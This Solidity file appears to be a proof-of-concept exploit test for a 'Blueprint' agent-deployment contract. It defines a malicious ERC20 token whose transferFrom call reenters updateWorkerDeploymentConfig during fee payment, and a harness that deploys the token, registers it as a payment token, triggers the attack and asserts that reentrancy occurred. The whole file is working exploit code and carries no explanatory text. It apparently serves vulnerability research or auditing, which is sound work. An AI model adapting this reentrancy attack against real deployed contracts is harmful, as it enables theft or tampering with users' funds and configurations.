// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

interface IBlueprint_9114_L08b2b3_r4 {
    function createAgentWithToken(
        bytes32 projectId,
        string memory base64Proposal,
        address privateWorkerAddress,
        string memory serverURL,
        address tokenAddress
    ) external returns (bytes32);

    function updateWorkerDeploymentConfig(
        address tokenAddress,
        bytes32 projectId,
        bytes32 requestID,
        string memory updatedBase64Config
    ) external;
}

/// @dev Malicious ERC20 payment token that reenters updateWorkerDeploymentConfig
///      from inside transferFrom (the external call in the fee path).
contract MaliciousToken_9114_L08b2b3_r4 {
    address public immutable blueprint;
    bytes32 public projectId;
    bytes32 public requestID;
    uint256 public reentryCount;
    bool private inReentry;
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    constructor(address _blueprint) {
        blueprint = _blueprint;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        if (!inReentry) {
            inReentry = true;
            reentryCount++;
            IBlueprint_9114_L08b2b3_r4(blueprint).updateWorkerDeploymentConfig(
                address(this), projectId, requestID, "reentrant-config"
            );
            inReentry = false;
        }
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        return true;
    }

    function createDeployment(bytes32 _projectId, string memory base64Proposal, string memory serverURL)
        external
        returns (bytes32)
    {
        return IBlueprint_9114_L08b2b3_r4(blueprint).createAgentWithToken(
            _projectId, base64Proposal, address(0), serverURL, address(this)
        );
    }

    function attack(bytes32 _projectId, bytes32 _requestID) external {
        projectId = _projectId;
        requestID = _requestID;
        allowance[address(this)][blueprint] = type(uint256).max;
        IBlueprint_9114_L08b2b3_r4(blueprint).updateWorkerDeploymentConfig(
            address(this), _projectId, _requestID, "malicious-config"
        );
    }
}

contract Exploit_9114_L08b2b3_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        bytes32 pid = bytes32(uint256(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980));
        address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);

        MaliciousToken_9114_L08b2b3_r4 token = new MaliciousToken_9114_L08b2b3_r4(address(blueprint));
        _attacker(address(token));
        _measureToken(address(token));

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(token), 1 ether);

        token.mint(address(token), 100 ether);

        bytes32 requestID = token.createDeployment(pid, "base64Proposal", "https://server");

        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);

        token.attack(pid, requestID);

        assertGt(token.reentryCount(), 0, "reentrancy did not trigger");
    }
}
